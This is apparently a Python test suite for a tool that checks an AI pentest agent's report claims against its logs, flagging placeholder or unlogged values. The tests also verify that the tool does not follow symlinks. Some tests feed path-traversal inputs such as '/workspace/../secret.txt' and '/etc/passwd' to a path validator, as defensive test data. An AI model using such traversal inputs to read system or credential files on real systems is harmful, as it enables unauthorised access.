class TestCheckClaimsCommand(ClaimsCase):
    """secops-flow.py check-claims on a saved report folder, in a child process like the CLI runs."""

    def folder(self, report="", msgs=None, terms=None, name=None):
        root = Path(tempfile.mkdtemp(dir=self.tmp)) / (name or "flow7-20261206-120000-x")
        (root / "workspace").mkdir(parents=True)
        fl = Flow()
        fl.run(10, "curl -si http://10.0.0.5/", f"Set-Cookie: PHPSESSID={word('cli')}")
        (root / "msglogs.json").write_text(json.dumps(fl.msgs if msgs is None else msgs))
        (root / "termlogs.json").write_text(json.dumps(fl.terms if terms is None else terms))
        if report is not None:
            (root / "workspace" / "REPORT.md").write_text(report)
        return root

    def cli(self, *args):
        return subprocess.run([sys.executable, "-I", str(FLOW_PY), "check-claims", *map(str, args)],
                              capture_output=True, text=True, timeout=120,
                              env=dict(os.environ, SECOPS=str(self.secops)))

    REPORT = f"Session PHPSESSID={word('cli')}\nAdmin token {jwt(ending='SIGNATURE')}\n"

    def test_writes_claims_check_md_owner_only(self):
        root = self.folder(self.REPORT)
        p = self.cli(root)
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertIn("claims: 1 of 2 values flagged (1 in output, 1 placeholder); no commands", p.stdout)
        out = root / "claims-check.md"
        self.assertEqual(stat.S_IMODE(out.stat().st_mode), 0o600)
        self.assertIn("### 2. JWT: placeholder", out.read_text())
        p = self.cli(root)                                     # again: replaced, not refused
        self.assertEqual(p.returncode, 0, p.stderr)

    def test_stdout_writes_nothing(self):
        root = self.folder(self.REPORT)
        p = self.cli(root, "--stdout")
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertTrue(p.stdout.startswith("# Claims vs. logs\n"))
        self.assertFalse((root / "claims-check.md").exists())

    def test_missing_or_broken_logs(self):
        root = self.folder(self.REPORT)
        (root / "termlogs.json").unlink()
        (root / "msglogs.json").write_text("[" * 100000)          # too deep for json: no RecursionError
        p = self.cli(root, "--stdout")
        self.assertEqual(p.returncode, 2)
        self.assertIn("has no readable msglogs.json or termlogs.json", p.stderr)
        (root / "msglogs.json").write_text('{"not": "a list"}')
        (root / "termlogs.json").write_text("[]")
        p = self.cli(root, "--stdout")
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertIn("Note: msglogs.json isn't a list of log rows: checked without it", p.stdout)
        self.assertIn("**2 of 2 values flagged (1 not in logs, 1 placeholder); no commands**", p.stdout)

    def test_no_link_is_followed(self):
        outside = Path(tempfile.mkdtemp(dir=self.tmp))
        (outside / "REPORT.md").write_text(f"stolen {jwt()}\n")
        (outside / "logs.json").write_text("[]")
        victim = outside / "victim.txt"
        victim.write_text("keep")
        root = self.folder(None)
        (root / "workspace" / "REPORT.md").symlink_to(outside / "REPORT.md")
        (root / "termlogs.json").unlink()
        (root / "termlogs.json").symlink_to(outside / "logs.json")
        (root / "claims-check.md").symlink_to(victim)
        p = self.cli(root)
        self.assertEqual(p.returncode, 0, p.stderr)
        text = (root / "claims-check.md").read_text()
        self.assertIn("nothing to check", text)                    # the linked REPORT.md wasn't read
        self.assertIn("termlogs.json is missing, unreadable, not a plain file", p.stdout + text)
        self.assertEqual(victim.read_text(), "keep")
        self.assertFalse((root / "claims-check.md").is_symlink())
        # a workspace that is a link isn't searched either
        root = self.folder(None)
        os.rmdir(root / "workspace")
        (root / "workspace").symlink_to(outside)
        p = self.cli(root, "--stdout")
        self.assertIn("nothing to check", p.stdout)

    def test_a_fifo_or_folder_named_report_md_is_skipped(self):
        root = self.folder(None)
        os.mkfifo(root / "workspace" / "REPORT.md")
        (root / "workspace" / "a" / "REPORT.md").mkdir(parents=True)
        (root / "workspace" / "sub").mkdir()
        (root / "workspace" / "sub" / "report.md").write_text(f"token {jwt(ending=9)}\n")
        p = self.cli(root, "--stdout")                         # doesn't hang on the FIFO
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertIn("Report text: `workspace/sub/report.md`", p.stdout)

    def test_report_messages_when_there_is_no_report_md(self):
        fl = Flow()
        fl.msg(50, "report", message="subtask: scan", result=f"Found flag{{{word('rm', 8)}}} on the box")
        root = self.folder(None, msgs=fl.msgs, terms=[])
        p = self.cli(root, "--stdout")
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertIn("Report text: pentagi's report messages (1; no REPORT.md)", p.stdout)
        self.assertIn("### 1. flag: agent-authored only", p.stdout)

    def test_a_folder_by_name_or_path(self):
        name = "flow8-20261206-120000-y"
        root = self.secops / "reports" / name
        (root / "workspace").mkdir(parents=True)
        (root / "msglogs.json").write_text("[]")
        p = self.cli(name, "--stdout")
        self.assertEqual(p.returncode, 0, p.stderr)
        p = self.cli(self.tmp / "nope")
        self.assertEqual(p.returncode, 2)
        self.assertIn("no such report folder", p.stderr)

    def test_a_failed_check_leaves_claims_check_md_alone(self):
        root = self.folder(self.REPORT)
        (root / "claims-check.md").write_text("earlier")
        boom = mock.MagicMock(side_effect=RuntimeError("agent text \x1b[8m"))
        with mock.patch.object(self.f, "check_claims", boom), \
                self.assertRaisesRegex(self.f.SyncError, r"^the claims check failed \(RuntimeError\); "
                                                         r"claims-check.md was left as it was$"):
            self.f.check_claims_folder(str(root))
        self.assertEqual((root / "claims-check.md").read_text(), "earlier")

    def test_for_report_answers_in_json(self):
        # what `report` runs in a child process: claims-check.md written, SUMMARY.md's section printed
        root = self.folder(self.REPORT)
        p = self.cli(root, "--for-report", "--logs-cut")
        self.assertEqual(p.returncode, 0, p.stderr)
        ans = json.loads(p.stdout)
        self.assertEqual((ans["flagged"], ans["written"]), (1, True))
        self.assertEqual(ans["summary"][:2], ["## Claims vs. logs", ""])
        self.assertIn("**1 of 2 values flagged (1 in output, 1 placeholder); no commands**", ans["summary"])
        self.assertIn("The logs were cut to their size limits", "\n".join(ans["summary"]))
        self.assertEqual(stat.S_IMODE((root / "claims-check.md").stat().st_mode), 0o600)
        # a failure is said by its type alone
        (root / "msglogs.json").unlink()
        (root / "termlogs.json").unlink()
        p = self.cli(root, "--for-report")
        self.assertEqual((p.returncode, json.loads(p.stdout)), (1, {"failed": "SyncError"}))

    def test_the_workspace_copys_files_are_the_agents_own(self):
        root = self.folder("- `scan.xml`\n- `loot.zip`\n")
        (root / "workspace" / "evidence").mkdir()
        (root / "workspace" / "evidence" / "scan.xml").write_text("<nmaprun/>")
        outside = Path(tempfile.mkdtemp(dir=self.tmp))
        (outside / "loot.zip").write_text("x")
        (root / "workspace" / "linked").symlink_to(outside, target_is_directory=True)     # not walked
        p = self.cli(root, "--stdout")
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertIn("### 1. file name: the agent's own file", p.stdout)
        self.assertIn("Why: the report's copy of /workspace has a file of that name", p.stdout)
        self.assertIn("### 2. file name: not in logs", p.stdout)
        self.assertEqual(self.f._ws_names(root), {"REPORT.md", "scan.xml"})              # not loot.zip
        # a workspace that is a link isn't walked either
        os.rename(root / "workspace", root / "ws")
        (root / "workspace").symlink_to(root / "ws", target_is_directory=True)
        self.assertEqual(self.f._ws_names(root), set())

    def test_workspace_paths_stay_in_the_workspace(self):
        root = self.folder("x")
        (root / "workspace" / "notes.txt").write_text("hello")
        (root / "secret.txt").write_text("outside")
        os.symlink(root / "secret.txt", root / "workspace" / "link.txt")
        ws = self.f._ws_bytes
        self.assertEqual(ws(root, "/workspace/notes.txt"), b"hello")
        self.assertEqual(ws(root, "/workspace/sub/../notes.txt"), b"hello")
        for path in ("/workspace/../secret.txt", "/etc/passwd", "workspace/notes.txt", "/workspace",
                     "/workspace/link.txt", "/workspace/missing"):
            with self.subTest(path=path):
                self.assertIsNone(ws(root, path))


if __name__ == "__main__":
    unittest.main()
